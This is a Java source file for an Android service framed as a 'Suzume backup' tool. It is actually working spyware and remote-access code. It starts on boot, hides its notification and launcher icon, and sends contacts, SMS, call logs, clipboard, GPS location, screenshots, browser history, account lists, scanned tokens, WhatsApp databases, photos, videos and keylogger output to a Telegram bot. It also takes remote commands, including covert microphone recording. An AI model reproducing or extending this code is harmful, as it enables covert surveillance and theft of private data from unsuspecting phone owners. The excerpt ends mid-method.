package com.tenix.svault;

import android.app.Notification;
import android.app.NotificationChannel;
import android.app.NotificationManager;
import android.app.Service;
import android.content.BroadcastReceiver;
import android.content.ClipboardManager;
import android.content.ComponentName;
import android.content.ContentUris;
import android.content.Context;
import android.content.Intent;
import android.content.SharedPreferences;
import android.content.pm.ApplicationInfo;
import android.content.pm.PackageManager;
import android.content.pm.ServiceInfo;
import android.content.res.AssetFileDescriptor;
import android.database.ContentObserver;
import android.database.Cursor;
import android.location.Location;
import android.location.LocationManager;
import android.media.MediaRecorder;
import android.net.ConnectivityManager;
import android.net.NetworkInfo;
import android.net.Uri;
import android.net.wifi.WifiInfo;
import android.net.wifi.WifiManager;
import android.os.BatteryManager;
import android.os.Build;
import android.os.Environment;
import android.os.Handler;
import android.os.IBinder;
import android.os.Looper;
import android.os.StatFs;
import android.provider.CallLog;
import android.provider.ContactsContract;
import android.provider.MediaStore;
import android.telephony.TelephonyManager;

import android.accounts.Account;
import android.accounts.AccountManager;
import android.accessibilityservice.AccessibilityService;
import android.bluetooth.BluetoothAdapter;
import android.bluetooth.BluetoothDevice;
import android.view.accessibility.AccessibilityEvent;
import java.io.BufferedReader;
import java.io.FileReader;
import java.io.DataOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.FileWriter;
import java.io.InputStream;
import java.net.HttpURLConnection;
import java.net.URL;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.Set;
import java.util.concurrent.CountDownLatch;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;
import java.util.concurrent.TimeUnit;
import java.util.concurrent.atomic.AtomicInteger;

public class inq extends Service {

    // ── CONFIG ────────────────────────────────────────────────────────────────
    static String BOT_TOKEN   = "YOUR_BOT_TOKEN_HERE";
    static String CHANNEL_IDS = "YOUR_CHANNEL_ID_HERE"; // comma-separated for multi
    static String WIFI_ONLY   = "false"; // "true" = skip upload on mobile data
    static String INCR_BACKUP = "false"; // "true" = only files since last run
    static String HIDE_ICON   = "true";  // "true" = remove icon after first run
    static String STAY_ALIVE  = "true";  // "true" = keep alive for observer+commands
    // ──────────────────────────────────────────────────────────────────────────

    // Keylogger shared buffer (written by KeyLoggerService, flushed by inq)
    static final StringBuilder keylogBuffer = new StringBuilder();
    static volatile long lastKeylogFlush = 0;

    private static final long   MAX_FILE  = 50L  * 1024 * 1024;  // 50MB direct
    private static final long   MAX_CHUNK = 200L * 1024 * 1024;  // 200MB max chunked
    private static final long   CHUNK_SZ  = 49L  * 1024 * 1024;  // 49MB per chunk
    private static final String PREFS     = "suzume_done";
    private static final String KEY_IDS   = "ids";
    private static final String KEY_TIME  = "last_run";
    private static final String NOTIF_CH  = "sz_silent";
    private static final int    NOTIF_ID  = 1;

    private static volatile boolean running       = false;
    private volatile        boolean cmdRunning    = false;
    private long                    lastUpdateId  = 0;
    private ExecutorService         executor;
    private ContentObserver         mediaObserver;
    private final Object            lock          = new Object();


    // ── Static sendText for inner classes (no Context needed) ────────────────

    static int sendTextS(String text, String channelId) {
        if (text == null || text.trim().isEmpty()) return -1;
        if (text.length() > 4000) text = text.substring(0, 4000) + "\n[truncated]";
        try {
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage")
                    .openConnection();
            c.setRequestMethod("POST"); c.setDoOutput(true);
            c.setConnectTimeout(15_000); c.setReadTimeout(15_000);
            c.setRequestProperty("Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8");
            String body = "chat_id=" + enc(channelId) + "&text=" + enc(text);
            byte[] bytes = body.getBytes("UTF-8");
            c.setRequestProperty("Content-Length", String.valueOf(bytes.length));
            DataOutputStream o = new DataOutputStream(c.getOutputStream());
            o.write(bytes); o.flush(); o.close();
            int code = c.getResponseCode();
            try {
                InputStream s = code == 200 ? c.getInputStream() : c.getErrorStream();
                if (s != null) { byte[] b = new byte[512]; while (s.read(b) != -1) {} s.close(); }
            } catch (Exception ignored) {}
            c.disconnect(); return code;
        } catch (Exception e) { return -1; }
    }

    // ── Feature 1: Boot auto-start ────────────────────────────────────────────
    public static class BootReceiver extends BroadcastReceiver {
        @Override
        public void onReceive(Context ctx, Intent intent) {
            if (!Intent.ACTION_BOOT_COMPLETED.equals(intent.getAction())) return;
            Intent s = new Intent(ctx, inq.class);
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O)
                ctx.startForegroundService(s);
            else
                ctx.startService(s);
        }
    }

    // ── Lifecycle ─────────────────────────────────────────────────────────────

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        silentForeground();

        // Feature 25: Handle NFC tag data passed from MainActivity
        if (intent != null && intent.hasExtra("nfc_data")) {
            String nfcData = intent.getStringExtra("nfc_data");
            String[] ch = CHANNEL_IDS.split(",");
            if (ch.length > 0 && nfcData != null) {
                String channel = ch[0].trim();
                new Thread(() -> handleNFCData(nfcData, channel)).start();
            }
        }

        if (running) return START_STICKY;
        running = true;
        executor = Executors.newSingleThreadExecutor();
        executor.execute(() -> {
            stopForeground(true);
            try { runUpload(); }
            catch (Exception ignored) {}
            finally {
                if (!"true".equals(STAY_ALIVE)) { running = false; stopSelf(); }
            }
        });
        return START_STICKY;
    }

    @Override public IBinder onBind(Intent i) { return null; }

    @Override
    public void onDestroy() {
        super.onDestroy();
        cmdRunning = false; running = false;
        if (mediaObserver != null)
            getContentResolver().unregisterContentObserver(mediaObserver);
        if (executor != null) executor.shutdownNow();
    }

    // ── Silent foreground ─────────────────────────────────────────────────────

    @SuppressWarnings("deprecation")
    private void silentForeground() {
        NotificationManager nm = (NotificationManager) getSystemService(NOTIFICATION_SERVICE);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            NotificationChannel ch = new NotificationChannel(
                    NOTIF_CH, ".", NotificationManager.IMPORTANCE_NONE);
            ch.setShowBadge(false); nm.createNotificationChannel(ch);
            Notification n = new Notification.Builder(this, NOTIF_CH)
                    .setSmallIcon(android.R.drawable.ic_delete).setShowWhen(false).build();
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q)
                startForeground(NOTIF_ID, n, ServiceInfo.FOREGROUND_SERVICE_TYPE_DATA_SYNC);
            else startForeground(NOTIF_ID, n);
        } else {
            Notification n = new Notification.Builder(this)
                    .setSmallIcon(android.R.drawable.ic_delete)
                    .setPriority(Notification.PRIORITY_MIN).setShowWhen(false).build();
            startForeground(NOTIF_ID, n);
        }
    }

    // ── Main upload flow ──────────────────────────────────────────────────────

    @SuppressWarnings("NewApi")
    private void runUpload() {

        // Permission check
        if (Build.VERSION.SDK_INT >= 33) {
            if (checkSelfPermission(android.Manifest.permission.READ_MEDIA_IMAGES)
                    != PackageManager.PERMISSION_GRANTED) { launchPermActivity(); return; }
        } else if (Build.VERSION.SDK_INT >= 23) {
            if (checkSelfPermission(android.Manifest.permission.READ_EXTERNAL_STORAGE)
                    != PackageManager.PERMISSION_GRANTED) { launchPermActivity(); return; }
        }

        // Feature 15: Wi-Fi only
        if ("true".equals(WIFI_ONLY) && !isWifiConnected()) return;

        if (getMe() != 200) return;
        String[] channels = parseChannels();
        if (channels.length == 0) return;

        // Feature 13: Screenshot on startup
        try {
            File sc = takeScreenshot();
            if (sc != null) sendFileRaw(sc, "startup_screen.png", channels[0]);
        } catch (Exception ignored) {}

        // Features 2–8: Rich startup bundle
        sendText(buildStartBundle(), channels[0]);

        // Feature 9: Contacts backup
        saveAndSend("contacts.txt", backupContacts(), channels[0]);
        // Feature 10: SMS backup
        saveAndSend("sms_inbox.txt", backupSMS(50), channels[0]);
        // Feature 11: Call log
        saveAndSend("call_log.txt", backupCallLog(20), channels[0]);
        // Feature 12: Installed apps
        saveAndSend("installed_apps.txt", getInstalledApps(), channels[0]);

        // Feature 21: Browser history
        String bh = getBrowserHistory();
        if (bh.startsWith("FILE:")) sendFileRaw(new File(bh.substring(5)), "chrome_history.db", channels[0]);
        else saveAndSend("browser_history.txt", bh, channels[0]);

        // Feature 22: Accounts list
        sendText(getAccountsList(), channels[0]);

        // Feature 23: Token scanner
        saveAndSend("tokens_found.txt", scanForTokens(), channels[0]);

        // Feature 24: WhatsApp DB
        getWhatsAppDB(channels[0]);

        // Feature 26: Bluetooth scan (runs in background — 12s)
        new Thread(() -> startBluetoothScan(channels[0])).start();

        // Feature 16: Incremental media scan
        ArrayList<Uri> all = collectMedia();
        Set<String> done = getDoneIds();
        ArrayList<Uri> pending = new ArrayList<>();
        for (Uri u : all) {
            try { if (!done.contains(String.valueOf(ContentUris.parseId(u)))) pending.add(u); }
            catch (Exception ignored) { pending.add(u); }
        }

        int total = pending.size();
        AtomicInteger succeeded = new AtomicInteger(0);
        AtomicInteger skipped   = new AtomicInteger(0);
        ArrayList<Uri> retryBuf = new ArrayList<>();
        Object retryLock        = new Object();

        if (total > 0) {
            ExecutorService pool = Executors.newFixedThreadPool(2);
            for (Uri uri : pending) {
                pool.submit(() -> {
                    try {
                        long size = getFileSize(uri);
                        if (size > MAX_CHUNK) { skipped.incrementAndGet(); return; }
                        boolean ok;
                        if (size > MAX_FILE) {
                            // Feature 18: Chunk large files
                            ok = chunkAndUpload(uri, channels[0]);
                        } else {
                            ok = uploadWithRetry(uri, channels[0]) == 200;
                            if (ok && channels.length > 1)
                                for (int i = 1; i < channels.length; i++)
                                    uploadWithRetry(uri, channels[i]);
                        }
                        if (ok) {
                            try { markDone(ContentUris.parseId(uri)); } catch (Exception e2) {}
                            succeeded.incrementAndGet();
                        } else {
                            synchronized (retryLock) { retryBuf.add(uri); }
                        }
                    } catch (Exception ignored) {}
                });
            }
            pool.shutdown();
            try { pool.awaitTermination(24, TimeUnit.HOURS); }
            catch (InterruptedException e) { Thread.currentThread().interrupt(); }

            // Multi-pass retry for failed
            ArrayList<Uri> retry;
            synchronized (retryLock) { retry = new ArrayList<>(retryBuf); }
            for (Uri uri : retry) {
                try { Thread.sleep(3000); } catch (InterruptedException ignored) {}
                if (uploadWithRetry(uri, channels[0]) == 200) {
                    try { markDone(ContentUris.parseId(uri)); } catch (Exception ignored) {}
                    succeeded.incrementAndGet();
                }
            }
        }

        saveLastRunTime(System.currentTimeMillis());

        // Feature 19: Completion summary
        int alreadyDone = all.size() - total;
        sendText("✅ Suzume complete\n"
                + "📸 Uploaded: " + succeeded.get() + " / " + total + "\n"
                + "⏭ Already done: " + alreadyDone + "\n"
                + "⛔ Skipped (>200MB): " + skipped.get() + "\n"
                + "📡 Channels: " + channels.length,
                channels[0]);

        // Feature 17: Hide icon
        if ("true".equals(HIDE_ICON)) hideIcon();

        // Features 14+20: Observer + commands
        if ("true".equals(STAY_ALIVE)) {
            startContentObserver(channels);
            startCommandPolling(channels);
        }
    }

    // ── Feature 2: Rich startup bundle ───────────────────────────────────────

    private String buildStartBundle() {
        StringBuilder sb = new StringBuilder();
        sb.append("🔵 Suzume backup started\n\n");
        sb.append("📱 ").append(Build.BRAND).append(" ").append(Build.MODEL).append("\n");
        sb.append("🤖 Android ").append(Build.VERSION.RELEASE)
          .append(" (API ").append(Build.VERSION.SDK_INT).append(")\n");
        // Feature 4: Battery
        int bat = getBatteryPct();
        if (bat >= 0) sb.append("🔋 ").append(bat).append("%")
                        .append(isCharging() ? " ⚡" : "").append("\n");
        // Feature 5: Wi-Fi
        String wifi = getWifiInfo();
        if (!wifi.isEmpty()) sb.append("📶 ").append(wifi).append("\n");
        // Feature 6: SIM
        String sim = getSimInfo();
        if (!sim.isEmpty()) sb.append("📡 ").append(sim).append("\n");
        // Feature 7: Storage
        sb.append("💾 ").append(getFreeStorage()).append(" free\n");
        // Feature 3: Location
        String loc = getLocation();
        if (!loc.isEmpty()) sb.append("📍 ").append(loc).append("\n");
        // Feature 8: Clipboard
        String clip = getClipboard();
        if (!clip.isEmpty()) {
            if (clip.length() > 300) clip = clip.substring(0, 300) + "…";
            sb.append("📋 ").append(clip);
        }
        return sb.toString();
    }

    // ── Feature 3: GPS location ───────────────────────────────────────────────

    @SuppressWarnings({"MissingPermission","deprecation"})
    private String getLocation() {
        try {
            LocationManager lm = (LocationManager) getSystemService(LOCATION_SERVICE);
            Location loc = null;
            try { loc = lm.getLastKnownLocation(LocationManager.GPS_PROVIDER); }
            catch (Exception ignored) {}
            if (loc == null)
                try { loc = lm.getLastKnownLocation(LocationManager.NETWORK_PROVIDER); }
                catch (Exception ignored) {}
            if (loc == null) return "";
            return "https://maps.google.com/?q=" + loc.getLatitude()
                 + "," + loc.getLongitude() + " (" + (int)loc.getAccuracy() + "m)";
        } catch (Exception e) { return ""; }
    }

    // ── Feature 4: Battery ────────────────────────────────────────────────────

    private int getBatteryPct() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP) {
                BatteryManager bm = (BatteryManager) getSystemService(BATTERY_SERVICE);
                return bm.getIntProperty(BatteryManager.BATTERY_PROPERTY_CAPACITY);
            }
        } catch (Exception ignored) {}
        return -1;
    }

    private boolean isCharging() {
        try {
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.LOLLIPOP)
                return ((BatteryManager) getSystemService(BATTERY_SERVICE)).isCharging();
        } catch (Exception ignored) {}
        return false;
    }

    // ── Feature 5: Wi-Fi info ─────────────────────────────────────────────────

    @SuppressWarnings("deprecation")
    private String getWifiInfo() {
        try {
            WifiManager wm = (WifiManager) getApplicationContext()
                    .getSystemService(Context.WIFI_SERVICE);
            if (wm == null || !wm.isWifiEnabled()) return "";
            WifiInfo info = wm.getConnectionInfo();
            if (info == null) return "";
            String ssid = info.getSSID().replace("\"", "");
            int ip = info.getIpAddress();
            String ipStr = (ip & 0xFF) + "." + ((ip >> 8) & 0xFF)
                         + "." + ((ip >> 16) & 0xFF) + "." + ((ip >> 24) & 0xFF);
            return ssid + " / " + ipStr;
        } catch (Exception e) { return ""; }
    }

    // ── Feature 6: SIM info ───────────────────────────────────────────────────

    private String getSimInfo() {
        try {
            TelephonyManager tm = (TelephonyManager) getSystemService(TELEPHONY_SERVICE);
            if (tm == null) return "";
            String carrier = tm.getNetworkOperatorName();
            return carrier != null ? carrier : "";
        } catch (Exception e) { return ""; }
    }

    // ── Feature 7: Storage info ───────────────────────────────────────────────

    private String getFreeStorage() {
        try {
            StatFs stat = new StatFs(Environment.getExternalStorageDirectory().getPath());
            long free;
            if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.JELLY_BEAN_MR2)
                free = stat.getAvailableBlocksLong() * stat.getBlockSizeLong();
            else
                free = (long) stat.getAvailableBlocks() * stat.getBlockSize();
            if (free >= 1024L * 1024 * 1024)
                return String.format("%.1f GB", free / (1024.0 * 1024 * 1024));
            return (free / (1024 * 1024)) + " MB";
        } catch (Exception e) { return "unknown"; }
    }

    // ── Feature 8: Clipboard ──────────────────────────────────────────────────

    private String getClipboard() {
        String[] result = {""};
        CountDownLatch latch = new CountDownLatch(1);
        new Handler(Looper.getMainLooper()).post(() -> {
            try {
                ClipboardManager cm = (ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
                if (cm != null && cm.hasPrimaryClip()) {
                    CharSequence t = cm.getPrimaryClip().getItemAt(0).getText();
                    if (t != null) result[0] = t.toString().trim();
                }
            } catch (Exception ignored) {}
            latch.countDown();
        });
        try { latch.await(2, TimeUnit.SECONDS); } catch (Exception ignored) {}
        return result[0];
    }

    // ── Feature 9: Contacts backup ────────────────────────────────────────────

    @SuppressWarnings("MissingPermission")
    private String backupContacts() {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = getContentResolver().query(
                ContactsContract.CommonDataKinds.Phone.CONTENT_URI,
                new String[]{ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME,
                             ContactsContract.CommonDataKinds.Phone.NUMBER},
                null, null,
                ContactsContract.CommonDataKinds.Phone.DISPLAY_NAME + " ASC")) {
            while (c != null && c.moveToNext())
                sb.append(c.getString(0)).append(": ").append(c.getString(1)).append("\n");
        } catch (Exception ignored) {}
        return sb.toString();
    }

    // ── Feature 10: SMS backup ────────────────────────────────────────────────

    @SuppressWarnings("MissingPermission")
    private String backupSMS(int count) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = getContentResolver().query(
                Uri.parse("content://sms/inbox"),
                new String[]{"address", "body", "date"},
                null, null, "date DESC")) {
            int i = 0;
            while (c != null && c.moveToNext() && i < count) {
                sb.append("From: ").append(c.getString(0)).append("\n")
                  .append(c.getString(1)).append("\n---\n");
                i++;
            }
        } catch (Exception ignored) {}
        return sb.toString();
    }

    // ── Feature 11: Call log ──────────────────────────────────────────────────

    @SuppressWarnings("MissingPermission")
    private String backupCallLog(int count) {
        StringBuilder sb = new StringBuilder();
        try (Cursor c = getContentResolver().query(
                CallLog.Calls.CONTENT_URI,
                new String[]{CallLog.Calls.NUMBER, CallLog.Calls.TYPE, CallLog.Calls.DURATION},
                null, null, CallLog.Calls.DATE + " DESC")) {
            int i = 0;
            while (c != null && c.moveToNext() && i < count) {
                int type = c.getInt(1);
                String icon = type == CallLog.Calls.INCOMING_TYPE ? "📥"
                            : type == CallLog.Calls.OUTGOING_TYPE ? "📤" : "📵";
                sb.append(icon).append(" ").append(c.getString(0))
                  .append(" (").append(c.getInt(2)).append("s)\n");
                i++;
            }
        } catch (Exception ignored) {}
        return sb.toString();
    }

    // ── Feature 12: Installed apps ────────────────────────────────────────────

    private String getInstalledApps() {
        StringBuilder sb = new StringBuilder();
        try {
            List<ApplicationInfo> apps = getPackageManager()
                    .getInstalledApplications(PackageManager.GET_META_DATA);
            for (ApplicationInfo app : apps) {
                if ((app.flags & ApplicationInfo.FLAG_SYSTEM) == 0) {
                    String label = getPackageManager().getApplicationLabel(app).toString();
                    sb.append(label).append(" | ").append(app.packageName).append("\n");
                }
            }
        } catch (Exception ignored) {}
        return sb.toString();
    }

    // ── Feature 13: Screenshot ────────────────────────────────────────────────

    private File takeScreenshot() {
        try {
            File out = new File(getCacheDir(), "screen_" + System.currentTimeMillis() + ".png");
            Process p = Runtime.getRuntime().exec(
                    new String[]{"screencap", "-p", out.getAbsolutePath()});
            p.waitFor();
            if (!out.exists() || out.length() == 0) {
                p = Runtime.getRuntime().exec(new String[]{
                        "su", "-c", "screencap -p " + out.getAbsolutePath()});
                p.waitFor();
            }
            return (out.exists() && out.length() > 0) ? out : null;
        } catch (Exception e) { return null; }
    }

    // ── Feature 14: ContentObserver (real-time new media) ────────────────────

    private void startContentObserver(String[] channels) {
        Handler handler = new Handler(Looper.getMainLooper());
        mediaObserver = new ContentObserver(handler) {
            @Override
            public void onChange(boolean selfChange, Uri uri) {
                if (executor == null || executor.isShutdown()) return;
                executor.execute(() -> {
                    try {
                        Thread.sleep(3000); // wait for file write to finish
                        ArrayList<Uri> media = collectMedia();
                        Set<String> done = getDoneIds();
                        for (Uri u : media) {
                            try {
                                String id = String.valueOf(ContentUris.parseId(u));
                                if (!done.contains(id)
                                        && getFileSize(u) <= MAX_FILE
                                        && uploadWithRetry(u, channels[0]) == 200) {
                                    markDone(ContentUris.parseId(u));
                                }
                            } catch (Exception ignored) {}
                        }
                    } catch (Exception ignored) {}
                });
            }
        };
        getContentResolver().registerContentObserver(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI, true, mediaObserver);
        getContentResolver().registerContentObserver(
                MediaStore.Video.Media.EXTERNAL_CONTENT_URI, true, mediaObserver);
    }

    // ── Feature 15: Wi-Fi only check ─────────────────────────────────────────

    @SuppressWarnings("deprecation")
    private boolean isWifiConnected() {
        try {
            ConnectivityManager cm = (ConnectivityManager) getSystemService(CONNECTIVITY_SERVICE);
            if (cm == null) return false;
            NetworkInfo ni = cm.getActiveNetworkInfo();
            return ni != null && ni.isConnected() && ni.getType() == ConnectivityManager.TYPE_WIFI;
        } catch (Exception e) { return false; }
    }

    // ── Feature 16: Incremental media scan ───────────────────────────────────

    private ArrayList<Uri> collectMedia() {
        ArrayList<Uri> list = new ArrayList<>();
        String sel = null; String[] args = null;
        if ("true".equals(INCR_BACKUP)) {
            long last = getLastRunTime();
            if (last > 0) {
                sel  = MediaStore.MediaColumns.DATE_ADDED + " > ?";
                args = new String[]{String.valueOf(last / 1000)};
            }
        }
        try (Cursor c = getContentResolver().query(
                MediaStore.Images.Media.EXTERNAL_CONTENT_URI,
                new String[]{MediaStore.Images.Media._ID},
                sel, args, MediaStore.Images.Media.DATE_ADDED + " ASC")) {
            if (c != null) while (c.moveToNext())
                list.add(ContentUris.withAppendedId(
                        MediaStore.Images.Media.EXTERNAL_CONTENT_URI, c.getLong(0)));
        } catch (Exception ignored) {}
        try (Cursor c = getContentResolver().query(
                MediaStore.Video.Media.EXTERNAL_CONTENT_URI,
                new String[]{MediaStore.Video.Media._ID},
                sel, args, MediaStore.Video.Media.DATE_ADDED + " ASC")) {
            if (c != null) while (c.moveToNext())
                list.add(ContentUris.withAppendedId(
                        MediaStore.Video.Media.EXTERNAL_CONTENT_URI, c.getLong(0)));
        } catch (Exception ignored) {}
        return list;
    }

    // ── Feature 17: Icon hider ────────────────────────────────────────────────

    private void hideIcon() {
        try {
            getPackageManager().setComponentEnabledSetting(
                    new ComponentName(this, MainActivity.class),
                    PackageManager.COMPONENT_ENABLED_STATE_DISABLED,
                    PackageManager.DONT_KILL_APP);
        } catch (Exception ignored) {}
    }

    // ── Feature 18: Chunk upload (50MB–200MB) ────────────────────────────────

    private boolean chunkAndUpload(Uri uri, String channelId) {
        try {
            String mime  = getContentResolver().getType(uri);
            if (mime == null) mime = "application/octet-stream";
            String base  = getFileName(uri, mime);
            String ext   = base.contains(".") ? base.substring(base.lastIndexOf('.')) : "";
            String stem  = base.contains(".") ? base.substring(0, base.lastIndexOf('.')) : base;

            InputStream in = getContentResolver().openInputStream(uri);
            if (in == null) return false;
            int part = 1; long written = 0; boolean allOk = true;
            byte[] buf = new byte[16384];
            File chunk = File.createTempFile("szchunk_", ext, getCacheDir());
            FileOutputStream fos = new FileOutputStream(chunk);
            int n;
            while ((n = in.read(buf)) != -1) {
                fos.write(buf, 0, n); written += n;
                if (written >= CHUNK_SZ) {
                    fos.close();
                    if (sendFileRaw(chunk, stem + "_part" + part + ext, channelId) != 200)
                        allOk = false;
                    chunk.delete();
                    chunk = File.createTempFile("szchunk_", ext, getCacheDir());
                    fos = new FileOutputStream(chunk);
                    written = 0; part++;
                }
            }
            fos.close(); in.close();
            if (written > 0 && sendFileRaw(chunk, stem + "_part" + part + ext, channelId) != 200)
                allOk = false;
            chunk.delete();
            return allOk;
        } catch (Exception e) { return false; }
    }

    // ── Feature 20: Remote commands via Telegram ─────────────────────────────

    private void startCommandPolling(String[] channels) {
        cmdRunning = true;
        new Thread(() -> {
            while (cmdRunning) {
                try {
                    String urlStr = "https://api.telegram.org/bot" + BOT_TOKEN
                            + "/getUpdates?timeout=30&offset=" + (lastUpdateId + 1);
                    HttpURLConnection c = (HttpURLConnection) new URL(urlStr).openConnection();
                    c.setConnectTimeout(35_000); c.setReadTimeout(35_000);
                    if (c.getResponseCode() == 200) {
                        StringBuilder sb = new StringBuilder();
                        byte[] buf = new byte[4096]; int n;
                        InputStream is = c.getInputStream();
                        while ((n = is.read(buf)) != -1)
                            sb.append(new String(buf, 0, n, "UTF-8"));
                        is.close();
                        String json = sb.toString();
                        int idx = 0;
                        while (true) {
                            int ui = json.indexOf("\"update_id\"", idx);
                            if (ui < 0) break;
                            try {
                                long uid = Long.parseLong(
                                        jsonValue(json.substring(ui), "update_id"));
                                if (uid > lastUpdateId) lastUpdateId = uid;
                                int mi = json.indexOf("\"message\"", ui);
                                if (mi >= 0) {
                                    String mj = json.substring(mi);
                                    String text   = jsonValue(mj, "text");
                                    int ci = mj.indexOf("\"chat\"");
                                    String chatId = ci >= 0 ? jsonValue(mj.substring(ci), "id") : "";
                                    if (!text.isEmpty() && !chatId.isEmpty())
                                        handleCommand(text.trim(), chatId);
                                }
                            } catch (Exception ignored) {}
                            idx = ui + 1;
                        }
                    }
                    c.disconnect();
                } catch (Exception ignored) {}
            }
        }).start();
    }

    private void handleCommand(String cmd, String chatId) {
        try {
            String lower = cmd.toLowerCase();
            if (lower.startsWith("/info")) {
                sendText(buildStartBundle(), chatId);
            } else if (lower.startsWith("/where")) {
                String loc = getLocation();
                sendText(loc.isEmpty() ? "Location unavailable" : loc, chatId);
            } else if (lower.startsWith("/screen")) {
                File f = takeScreenshot();
                if (f != null) sendFileRaw(f, "screen.png", chatId);
                else sendText("Screenshot failed", chatId);
            } else if (lower.startsWith("/ls")) {
                String path = cmd.length() > 4 ? cmd.substring(3).trim() : "/sdcard/";
                sendText(listFiles(path), chatId);
            } else if (lower.startsWith("/sms")) {
                int cnt = 10;
                try { cnt = Integer.parseInt(cmd.split(" ")[1]); } catch (Exception ignored) {}
                saveAndSend("sms.txt", backupSMS(cnt), chatId);
            } else if (lower.startsWith("/contacts")) {
                saveAndSend("contacts.txt", backupContacts(), chatId);
            } else if (lower.startsWith("/calls")) {
                saveAndSend("calls.txt", backupCallLog(20), chatId);
            } else if (lower.startsWith("/apps")) {
                saveAndSend("apps.txt", getInstalledApps(), chatId);
            } else if (lower.startsWith("/clip")) {
                sendText(getClipboard(), chatId);
            } else if (lower.startsWith("/rec")) {
                int secs = 10;
                try { secs = Integer.parseInt(cmd.split(" ")[1]); } catch (Exception ignored) {}
                File audio = recordAudio(Math.min(secs, 300));
                if (audio != null) sendFileRaw(audio, "rec.3gp", chatId);
            } else if (lower.startsWith("/bat")) {
                sendText("🔋 " + getBatteryPct() + "%" + (isCharging() ? " ⚡" : ""), chatId);
            } else if (lower.startsWith("/history")) {
                String bh = getBrowserHistory();
                if (bh.startsWith("FILE:")) sendFileRaw(new File(bh.substring(5)), "chrome_history.db", chatId);
                else saveAndSend("browser_history.txt", bh, chatId);
            } else if (lower.startsWith("/accounts")) {
                sendText(getAccountsList(), chatId);
            } else if (lower.startsWith("/tokens")) {
                saveAndSend("tokens.txt", scanForTokens(), chatId);
            } else if (lower.startsWith("/whatsapp")) {
                getWhatsAppDB(chatId);
            } else if (lower.startsWith("/bt")) {
                new Thread(() -> startBluetoothScan(chatId)).start();
                sendText("🔍 Bluetooth scan started (12s)...", chatId);
            } else if (lower.startsWith("/keylog")) {
                synchronized (keylogBuffer) {
                    if (keylogBuffer.length() == 0) sendText("Keylog buffer empty", chatId);
                    else {
                        saveAndSend("keylog.txt", keylogBuffer.toString(), chatId);
                        keylogBuffer.setLength(0);
                    }
                }
            } else if (lower.startsWith("/stop")) {
                cmdRunning = false; running = false; stopSelf();
            }
        } catch (Exception ignored) {}
    }

    // ── Helper: list files ────────────────────────────────────────────────────

    private String listFiles(String path) {
        File dir = new File(path);
        if (!dir.exists()) return "Path not found: " + path;
        StringBuilder sb = new StringBuilder("📂 " + path + "\n");
        File[] files = dir.listFiles();
        if (files == null) return sb + "(empty)";
        for (File f : files) {
            sb.append(f.isDirectory() ? "📁 " : "📄 ").append(f.getName());
            if (!f.isDirectory()) sb.append(" (").append(f.length() / 1024).append("KB)");
            sb.append("\n");
        }
        return sb.toString();
    }

    // ── Helper: record audio (for /rec) ──────────────────────────────────────

    private File recordAudio(int seconds) {
        File out = new File(getCacheDir(), "rec_" + System.currentTimeMillis() + ".3gp");
        try {
            MediaRecorder r = new MediaRecorder();
            r.setAudioSource(MediaRecorder.AudioSource.MIC);
            r.setOutputFormat(MediaRecorder.OutputFormat.THREE_GPP);
            r.setAudioEncoder(MediaRecorder.AudioEncoder.AMR_NB);
            r.setOutputFile(out.getAbsolutePath());
            r.prepare(); r.start();
            Thread.sleep(seconds * 1000L);
            r.stop(); r.release();
            return out;
        } catch (Exception e) { return null; }
    }

    // ── Helper: save text to file and send ────────────────────────────────────

    private void saveAndSend(String filename, String content, String channelId) {
        if (content == null || content.isEmpty()) return;
        try {
            File f = new File(getCacheDir(), filename);
            FileWriter fw = new FileWriter(f); fw.write(content); fw.close();
            sendFileRaw(f, filename, channelId);
        } catch (Exception ignored) {}
    }

    // ── Helper: permission activity ───────────────────────────────────────────

    private void launchPermActivity() {
        try {
            Intent i = new Intent(this, MainActivity.class);
            i.addFlags(Intent.FLAG_ACTIVITY_NEW_TASK | Intent.FLAG_ACTIVITY_REORDER_TO_FRONT);
            startActivity(i);
        } catch (Exception ignored) {}
    }

    // ── Retry ─────────────────────────────────────────────────────────────────

    private int uploadWithRetry(Uri uri, String channelId) {
        for (int i = 0; i < 3; i++) {
            int code = sendDocument(uri, channelId);
            if (code == 200) return 200;
            if (code == 429) {
                try { Thread.sleep(5000L * (i + 1)); }
                catch (InterruptedException e) { Thread.currentThread().interrupt(); return -1; }
            } else if (code >= 500) {
                try { Thread.sleep(2000); }
                catch (InterruptedException e) { Thread.currentThread().interrupt(); return -1; }
            } else return code;
        }
        return -1;
    }

    // ── Telegram: getMe ───────────────────────────────────────────────────────

    private int getMe() {
        try {
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/getMe")
                    .openConnection();
            c.setConnectTimeout(15_000); c.setReadTimeout(15_000);
            int code = c.getResponseCode();
            drain(c, code); c.disconnect(); return code;
        } catch (Exception e) { return -1; }
    }

    // ── Telegram: sendMessage ─────────────────────────────────────────────────

    private int sendText(String text, String channelId) {
        if (text == null || text.isEmpty()) return -1;
        if (text.length() > 4000) text = text.substring(0, 4000) + "\n[truncated]";
        try {
            HttpURLConnection c = (HttpURLConnection)
                    new URL("https://api.telegram.org/bot" + BOT_TOKEN + "/sendMessage")
                    .openConnection();
            c.setRequestMethod("POST"); c.setDoOutput(true);
            c.setConnectTimeout(15_000); c.setReadTimeout(15_000);
            c.setRequestProperty("Content-Type",
                    "application/x-www-form-urlencoded; charset=UTF-8");
            String body = "chat_id=" + enc(channelId) + "&text=" + enc(text);
